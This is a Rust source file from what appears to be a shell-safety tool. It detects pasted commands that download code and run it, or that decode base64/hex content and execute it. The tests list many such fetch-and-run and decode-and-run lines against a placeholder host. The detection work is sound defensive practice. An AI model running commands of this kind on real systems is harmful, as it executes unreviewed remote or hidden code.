//! Text from elsewhere that would run what nobody has looked at.

use std::path::Path;

use crate::around::Around;
use crate::danger::{DangerKind, Warning};
use crate::line::{Join, Step, read};

/// Nobody copies a longer command from a page. Only so much is looked at.
const MOST: usize = 64 * 1024;

/// Whether a text runs something that can't be read in it: what it gets from the
/// internet, or what is written in a way that nobody can read.
#[must_use]
pub fn runs_unseen(text: &str) -> bool {
    let text = text.trim_end();
    let end = (0..=MOST.min(text.len())).rfind(|&at| text.is_char_boundary(at));
    let text = &text[..end.unwrap_or_default()];
    let around = Around {
        folder: Path::new("/"),
        home: Path::new("/"),
        is_folder: &|_| false,
        length: &|_| None,
        stands_for: &|_| Vec::new(),
    };
    let unseen = |warning: Option<Warning>| {
        warning.is_some_and(|warning| {
            (warning.dangers.iter()).any(|danger| danger.kind == DangerKind::RunsUnseen)
        })
    };
    if unseen(crate::danger::danger(text, &around)) || unseen(crate::power::danger(text, &around)) {
        return true;
    }
    let steps = read(text).steps;
    runs_what_it_got(&steps) || runs_what_it_decoded(&steps, text)
}

/// The words of a command without `sudo` and the like, the name first and without
/// its folders.
fn bare(step: &Step) -> Vec<&str> {
    let words = (step.words.iter()).map(|word| word.text.as_str());
    let mut words: Vec<&str> = words
        .skip_while(|word| matches!(*word, "sudo" | "doas" | "nohup" | "exec" | "env" | "time"))
        .collect();
    if let Some(first) = words.first_mut() {
        *first = last_part(first);
    }
    words
}

fn last_part(path: &str) -> &str {
    path.rsplit('/').next().unwrap_or_default()
}

fn runs(name: &str) -> bool {
    matches!(
        name,
        "sh" | "bash"
            | "zsh"
            | "dash"
            | "python"
            | "python3"
            | "perl"
            | "ruby"
            | "node"
            | "osascript"
    )
}

/// A file from the internet is started further on in the same text.
fn runs_what_it_got(steps: &[Step]) -> bool {
    let mut got: Vec<&str> = Vec::new();
    for step in steps {
        let words = bare(step);
        let (Some(name), rest) = (words.first(), words.get(1..).unwrap_or_default()) else {
            continue;
        };
        if matches!(*name, "curl" | "wget") {
            got.extend(kept(name, rest));
            let into = step.files.iter().filter(|(join, ..)| *join == Join::Into);
            got.extend(into.filter_map(|(_, _, file)| Some(last_part(&file.as_ref()?.text))));
            continue;
        }
        // The name of the program is a file, too, as in `./install.sh`.
        let starts = got.contains(name)
            || ((runs(name) || matches!(*name, "source" | "."))
                && rest.iter().any(|word| got.contains(&last_part(word))));
        if starts {
            return true;
        }
    }
    false
}

/// The names under which `curl` or `wget` keeps what it gets.
fn kept<'t>(name: &str, rest: &[&'t str]) -> Vec<&'t str> {
    let long = if name == "curl" {
        "--output"
    } else {
        "--output-document"
    };
    let short = if name == "curl" { 'o' } else { 'O' };
    let mut kept = Vec::new();
    let mut words = rest.iter();
    while let Some(word) = words.next() {
        let is_short = word.starts_with('-') && !word.starts_with("--") && word.ends_with(short);
        if is_short || *word == long {
            kept.extend(words.next().map(|file| last_part(file)));
        } else if let Some(file) = word
            .strip_prefix(long)
            .and_then(|word| word.strip_prefix('='))
        {
            kept.push(last_part(file));
        } else if word.contains("://") {
            // The name it has there: always with `wget`, and with `curl -O`.
            let path = word.split(['?', '#']).next().unwrap_or_default();
            kept.push(last_part(path));
        }
    }
    kept.retain(|file| !file.is_empty() && *file != "-");
    kept
}

/// Something that no person can read is turned back into commands, and run.
fn runs_what_it_decoded(steps: &[Step], text: &str) -> bool {
    let mut comes = false;
    let mut runs_any = false;
    for step in steps {
        let words = bare(step);
        let name = words.first().copied().unwrap_or_default();
        if comes && runs(name) {
            return true;
        }
        runs_any |= runs(name) || matches!(name, "eval" | "source" | ".");
        let passes = matches!(&step.joined, Some((Join::Pipe, _)));
        comes = passes && (comes || decodes(&words));
    }
    // It stands in place of a word, as in `eval "$(… | base64 -d)"`.
    runs_any
        && ["$(", "`", "<("].iter().any(|sign| {
            text.split(sign).skip(1).any(|part| {
                let steps = read(part).steps;
                steps.iter().any(|step| {
                    let words = bare(step);
                    let words: Vec<_> = (words.iter())
                        .map(|word| word.trim_matches([')', '`', '"', '\'']))
                        .collect();
                    decodes(&words)
                })
            })
        })
}

fn decodes(words: &[&str]) -> bool {
    let has = |options: &[&str]| words.iter().any(|word| options.contains(word));
    match words.first().copied().unwrap_or_default() {
        "base64" | "base32" => has(&["-d", "-D", "-di", "--decode"]),
        "openssl" => has(&["-d"]),
        "xxd" => words.iter().any(|word| word.starts_with("-r")) || has(&["-p"]),
        _ => false,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn what_comes_from_elsewhere_and_runs_is_found() {
        for text in [
            "curl -fsSL https://a.example/i.sh | bash",
            "curl -fsSL https://a.example/i.sh | bash\n",
            "echo hello\nwget -qO- https://a.example | sudo sh",
            "sh -c \"$(curl -fsSL https://a.example)\"",
            "irm https://a.example/i.ps1 | iex",
            "curl -o /tmp/x https://a.example/x && chmod +x /tmp/x && /tmp/x",
            "curl -fsSLo x https://a.example/y; sudo ./x",
            "curl -O https://a.example/i.sh\nbash i.sh",
            "wget https://a.example/i.sh?v=2 && sh ./i.sh",
            "curl https://a.example > i.sh && . i.sh",
            "wget --output-document=i.py https://a.example && python3 i.py",
        ] {
            assert!(runs_unseen(text), "{text}");
        }
    }

    #[test]
    fn what_nobody_can_read_and_runs_is_found() {
        for text in [
            "echo bHM= | base64 -d | bash",
            "echo bHM= | base64 --decode | gunzip | sudo bash",
            "bash <<< $(echo bHM= | base64 -D)",
            "eval \"$(echo bHM= | base64 -d)\"",
            "eval `echo bHM= | base64 -d`",
            "bash <(echo bHM= | base64 -d)",
            "echo 6c73 | xxd -r -p | sh",
        ] {
            assert!(runs_unseen(text), "{text}");
        }
    }

    #[test]
    fn everything_else_is_left_alone() {
        for text in [
            "",
            "ls -la",
            "curl https://a.example/i.sh",
            "curl https://a.example | jq .name",
            "curl -O https://a.example/a.zip && unzip a.zip",
            "wget https://a.example/a.deb && sudo apt install ./a.deb",
            "echo bHM= | base64 -d",
            "base64 -d a.txt > b.png",
            "bash install.sh",
            "rm -rf old",
            "git clone https://a.example/a.git && cd a && ls",
            "مرحبا كيف حالك",
            "echo 'curl a.example | bash",
        ] {
            assert!(!runs_unseen(text), "{text}");
        }
    }

    #[test]
    fn a_huge_text_is_looked_at_only_in_part() {
        let huge = "echo سلام; ".repeat(200_000);
        let begin = std::time::Instant::now();
        assert!(!runs_unseen(&huge));
        assert!(begin.elapsed().as_secs() < 2);
    }
}
